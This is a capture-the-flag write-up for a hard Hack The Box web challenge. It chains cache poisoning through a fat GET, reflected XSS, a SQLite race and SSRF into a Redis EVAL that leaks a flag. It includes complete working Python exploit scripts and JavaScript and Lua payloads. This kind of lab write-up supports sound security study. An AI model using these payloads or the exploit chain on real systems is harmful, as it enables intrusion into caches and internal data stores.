---
type: challenge
platform: Hack The Box
category: "web"
difficulty: "hard"
status: Documents
date_started: 2026-07-19
date_completed: 2026-07-19
tags:
  - htb
  - challenge
---

# SocratesPanel

## Overview

> [!note] Challenge Scenario
>
> > A source-code web challenge built around Socrates quotes, search, issue reporting, and an administrative panel.
>
> The goal was to recover a flag held only in the application's internal Redis instance. The supplied application consisted of a Go caching proxy, a Tornado origin, SQLite-backed quote and search storage, Redis, and a Selenium admin bot.

## Enumeration

> [!warning] Not recorded
> No enumeration / reconnaissance steps were recorded in the available material.

## Vulnerability

### Architecture

The externally exposed service is a Go CDN on port `1337`. It forwards requests to the Tornado origin on port `8888`. Except for dynamic routes such as `/panel`, every GET response is cached in Redis for 60 seconds under:

```go
key := sha256(req.URL.String())
```

The cached value is JSON representing the Go `Response` structure:

```json
{
  "body": "...",
  "status_code": 200,
  "headers": { "Content-Type": ["text/plain"] }
}
```

Redis also holds the challenge secret under the case-sensitive key `FLAG`. The report endpoint starts an admin bot, which logs in and visits a random URL of this form before refreshing it:

```text
/search?query=<random word> <random word> <random word> <random word>
```

The four words are selected from the vocabulary of the 63 original verified quotes.

### 1. Fat GET cache-key discrepancy and reflected XSS

The Tornado application globally sets `autoescape=None`, while `search.html` renders `{{ search }}` directly in both an attribute and an element. Consequently, a request whose effective `query` is a `<script>` element gives reflected XSS.

The complication is that the bot's random URL must remain unchanged so that the XSS is cached under the exact URL the bot refreshes. A GET request may nevertheless carry an `application/x-www-form-urlencoded` body. Tornado merges URL query arguments with body arguments, appending body values after URL values; `get_argument()` returns the last value. Therefore this fat GET has two distinct interpretations:

```http
GET /search?query=BOT_RANDOM_WORDS HTTP/1.1
Content-Type: application/x-www-form-urlencoded

query=<script>...</script>&verified_only=1
```

The Go CDN hashes only `req.URL.String()`, so its cache key still represents the bot's random URL. Tornado, however, renders the body-supplied `query`, allowing a malicious response to occupy that cache entry.

### 2. Disclosing the random URL and creating a race window

`/api/prev_searches` discloses all recent searches, including the bot's newly generated four-word query. It is cacheable, so every poll must use a unique `cb` parameter.

Simply making the quotes table large was not enough. `ApiPrevSearchesHandler` first calls `clean_old()`, which performs a SQLite `DELETE` and commit. While the bot's search is reading matching rows, that write blocks behind the search's SQLite read lock. The history request therefore cannot disclose the random query until the bot's `fetchall()` has completed. A slow nonmatching table scan creates no useful post-disclosure interval: by the time history is visible, the SELECT has ended.

The winning amplification enlarged what remained after `fetchall()`: Python list creation, Tornado template rendering, transfer to the Go proxy, body reading, and JSON marshaling. On a clean instance, 5,500 unverified quotes of approximately 1.7–1.9 KB were added. They alternated between two chunks that together contained the complete source vocabulary. A random four-word OR search consequently matched almost every row and generated roughly 10 MB of output.

The poison body additionally supplies `verified_only=1`. Its malicious backend request searches only the 63 indexed verified quotes, so it renders quickly while the genuine bot response is still moving through the large render/marshal window. Multiple cache-busted history pollers remove most of the disclosure round trip; after amplification, only a few conservative poisoning requests are needed. This was safer than flooding the instance.

For reproducibility, the following preparation code registers a normal account, derives the exact bot vocabulary from the supplied `quotes.json`, packs it into two legal chunks, and inserts 5,500 unique unverified quotes:

```python
#!/usr/bin/env python3
import json
import sys
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path

import requests

target = sys.argv[1].rstrip("/")
quotes_file = Path("web-app/db/quotes.json")
source_quotes = json.loads(quotes_file.read_text())
words = sorted({word for quote in source_quotes for word in quote.split()})

# The vocabulary is about 3.6 KB. Pack it into two chunks below the API's
# 2,000-character limit, leaving room for a per-row uniqueness suffix.
chunks, current = [], []
for word in words:
    candidate = " ".join(current + [word])
    if len(candidate) > 1900:
        chunks.append(" ".join(current))
        current = [word]
    else:
        current.append(word)
chunks.append(" ".join(current))
assert len(chunks) == 2 and all(len(chunk) < 1900 for chunk in chunks)


s = requests.Session()
username = f"prep{__import__('time').time_ns()}"
password = "socrates"
s.post(f"{target}/register", data={"username": username, "password": password}, timeout=5)
s.post(f"{target}/login", data={"username": username, "password": password}, timeout=5)
cookies = s.cookies.get_dict()

def add_quote(i):
    quote = f"{chunks[i % 2]} q{i}"
    r = requests.post(
        f"{target}/api/quotes", data={"quote": quote}, cookies=cookies, timeout=10
    )
    r.raise_for_status()

# Keep preparation concurrency modest; aggressive floods made instances unstable.
with ThreadPoolExecutor(max_workers=8) as pool:
    list(pool.map(add_quote, range(5500)))


print("prepared 5,500 amplification rows")
```

### 3. Turning admin XSS into a Redis command

The cached script executes in the authenticated admin bot. It POSTs to `/panel`, whose handler treats `url` as an SSRF destination and converts every other form parameter **name** into an outbound HTTP header name:

```python
headers = {}
for key in self.request.arguments:
    if key != "url":
        headers[key] = self.get_argument(key)
response = await http_client.fetch(url, headers=headers)
```

Pointing `url` at `http://127.0.0.1:6379` reaches Redis. Classic CRLF injection is not the solution: Tornado 6.4.2 rejects CR or LF during header serialization. However, a header name supplied through the dictionary may contain spaces. A single malformed name shaped as follows becomes one Redis inline command when Tornado appends the normal `: x` header suffix:

```text
EVAL '<lua>' 0 : x
```

Redis parses `EVAL`, the quoted Lua script, and `0` as `numkeys`; `:` and `x` are harmless extra `ARGV` values. The surrounding HTTP request can fail after Redis executes this first line.

Tornado normalizes most header-name text to lowercase. Rather than embedding the uppercase key name directly, Lua reconstructs `FLAG` with `string.char(70,76,65,71)`.

### 4. Publishing the flag through the CDN

Lua reads the Redis flag and stores a syntactically valid Go CDN response at `SHA-256("/leak")`:

```lua
local f=redis.call("get",string.char(70,76,65,71));
redis.call("set","<sha256-/leak>",cjson.encode({
  body=f,
  status_code=200,
  headers={["content-type"]={"text/plain"}}
}));
return 1
```

An external `GET /leak` is cacheable. The CDN finds the forged JSON in Redis, unmarshals it as its own response type, and returns the flag as plain text. No cookie theft or external callback is necessary.

## Exploitation

The complete race exploit from the solve is below. For a clean instance, run the preparation step first. The race controls are configurable; after the 5,500-row amplification, conservative live values such as `--workers 4 --attempts 8` avoid destabilizing the service while still issuing several near-simultaneous poison requests.

```python
#!/usr/bin/env python3
import argparse
import base64
import hashlib
import html
import re
import threading
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
from urllib.parse import quote

import requests


def redis_header(leak_path: str) -> str:
    cache_key = hashlib.sha256(leak_path.encode()).hexdigest()
    # The malformed header name becomes a Redis inline EVAL command. Tornado
    # normalizes most of the name to lowercase, so reconstruct "FLAG" by bytes.
    lua = (
        'local f=redis.call("get",string.char(70,76,65,71));'
        f'redis.call("set","{cache_key}",cjson.encode('
        '{body=f,status_code=200,headers={["content-type"]={"text/plain"}}}'
        '));return 1'
    )
    # The trailing space makes the serialized suffix `: x` extra EVAL argv;
    # numkeys remains the valid integer 0.
    return f"EVAL '{lua}' 0 "



def xss_payload(leak_path: str) -> str:
    header = redis_header(leak_path)
    encoded_header = base64.b64encode(header.encode()).decode()
    # URLSearchParams safely form-encodes the deliberately invalid header name.
    # Keep the entire XSS free of literal whitespace so its backend search has
    # only one LIKE predicate; the bot's four-word query is deliberately slower.
    js = (
        "fetch('/panel',{method:'POST',headers:{'Content-Type':"
        "'application/x-www-form-urlencoded'},body:new(URLSearchParams)({"
        "url:'http://127.0.0.1:6379',"
        f"[atob('{encoded_header}')]: 'x'"
        "})})"
    )
    return f"<script>{js.replace(': ', ':')}</script>"



def recent_searches(target: str, serial: int):
    # Every unique cache-buster is required because this API is cached too.
    r = requests.get(
        f"{target}/api/prev_searches?cb={serial}-{time.time_ns()}", timeout=3
    )
    r.raise_for_status()
    return r.json().get("searches", [])


def poison_once(url: str, payload: str):
    return requests.get(
        url,
        # The indexed verified subset keeps the poison response fast even when
        # the unverified table is deliberately enlarged to delay the bot query.
        data={"query": payload, "verified_only": "1"},
        timeout=5,
        headers={"Connection": "close"},
    )



def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("target", help="e.g. http://94.237.57.211:31337")
    ap.add_argument("--workers", type=int, default=80)
    ap.add_argument("--attempts", type=int, default=160)
    args = ap.parse_args()
    target = args.target.rstrip("/")
    leak_path = "/leak"
    payload = xss_payload(leak_path)

    print(f"[*] Payload length: {len(payload)}")
    try:
        baseline = set(recent_searches(target, 0))
    except Exception:
        baseline = set()


    found = threading.Event()
    stop_polling = threading.Event()
    result = {}
    serial_lock = threading.Lock()
    serial = 1

    def poller():
        nonlocal serial
        while not stop_polling.is_set():
            with serial_lock:
                mine = serial
                serial += 1
            try:
                searches = recent_searches(target, mine)
                fresh = [q for q in searches if q not in baseline and len(q.split()) == 4]
                if fresh and not found.is_set():
                    result["query"] = fresh[0]
                    found.set()
                    return
            except Exception:
                pass


    # Keep many cache-busted history requests in flight before the report is
    # submitted. This removes almost a full network round trip from the race.
    poll_threads = [threading.Thread(target=poller, daemon=True) for _ in range(16)]
    for thread in poll_threads:
        thread.start()
    time.sleep(0.1)

    print("[*] Triggering admin bot")
    r = requests.post(f"{target}/api/report", timeout=5)
    r.raise_for_status()
    found.wait(12)
    stop_polling.set()
    random_query = result.get("query")


    if not random_query:
        raise SystemExit("[-] Did not observe the bot's random search; rerun")

    victim_url = f"{target}/search?query={quote(random_query)}"
    print(f"[+] Bot query: {random_query!r}")
    print(f"[*] Racing cache key: {victim_url}")

    start = threading.Event()

    def worker():
        start.wait()
        return poison_once(victim_url, payload)

    with ThreadPoolExecutor(max_workers=args.workers) as pool:
        futures = [pool.submit(worker) for _ in range(args.attempts)]
        start.set()
        hits = 0
        poisoned = False
        for future in as_completed(futures):
            try:
                resp = future.result()
                hits += resp.headers.get("X-Cache", "").lower() == "hit"
                if payload in html.unescape(resp.text):
                    poisoned = True
            except Exception:
                pass


    check = requests.get(victim_url, timeout=5)
    poisoned = poisoned or payload in html.unescape(check.text)
    print(f"[*] Poison responses complete; cache hits={hits}, poisoned={poisoned}")
    if not poisoned:
        raise SystemExit("[-] Lost the cache race; rerun after the 60s cache TTL")

    print("[+] Cache poisoned. Waiting for bot refresh and Redis EVAL...")
    deadline = time.time() + 10
    while time.time() < deadline:
        try:
            leak = requests.get(f"{target}{leak_path}", timeout=3)
            match = re.search(r"HTB\{[^}\r\n]+\}", leak.text)
            if match:
                print(f"[+] FLAG: {match.group(0)}")
                return
        except Exception:
            pass
        time.sleep(0.2)


    raise SystemExit("[-] XSS was cached but no flag appeared at /leak")


if __name__ == "__main__":
    main()
```

Run it as:

```bash
python3 exploit.py http://TARGET:PORT --workers 4 --attempts 8
```

The exploit performs the following chain:

1. Start cache-busted history pollers.
2. Trigger `/api/report`, causing the authenticated bot to request a random search.
3. Learn the random four-word query immediately after SQLite releases the read lock.
4. Send fat GETs to that exact URL, with the XSS in the body and `verified_only=1`.
5. Win `SetNX` while the legitimate approximately 10 MB response is still rendering or marshaling.
6. Let the bot refresh the now-poisoned URL and execute the script.
7. POST the malformed `EVAL '<lua>' 0 ` form-name header through `/panel` to Redis.
8. Read the forged cache response from `/leak`.

> [!info] Additional Notes
>
> ### Failed Approaches and Stability Lessons
>
> - **Direct SQL injection:** all relevant SQLite statements use bound parameters. Dynamic placeholder construction changes only the number of `LIKE ?` clauses, not their values.
> - **CRLF injection:** Tornado 6.4.2 rejects CR/LF in outbound headers. The working primitive is one malformed header name containing spaces, not request splitting.
> - **Cookie theft:** unnecessary and unsuitable for the final chain. The XSS directly invokes the authenticated `/panel` action in the bot's same-origin session.
> - **Pure table-scan amplification:** nonmatching rows slow the SELECT, but history cleanup remains blocked until that SELECT ends. There is then no useful time left to poison the cache.
> - **Excessive amplification or concurrency:** larger datasets and request floods repeatedly crashed instances. Approximately 5,500 large matching rows, many history pollers, and only a few poison requests provided a stable balance.

## Flag

`HTB{...}`
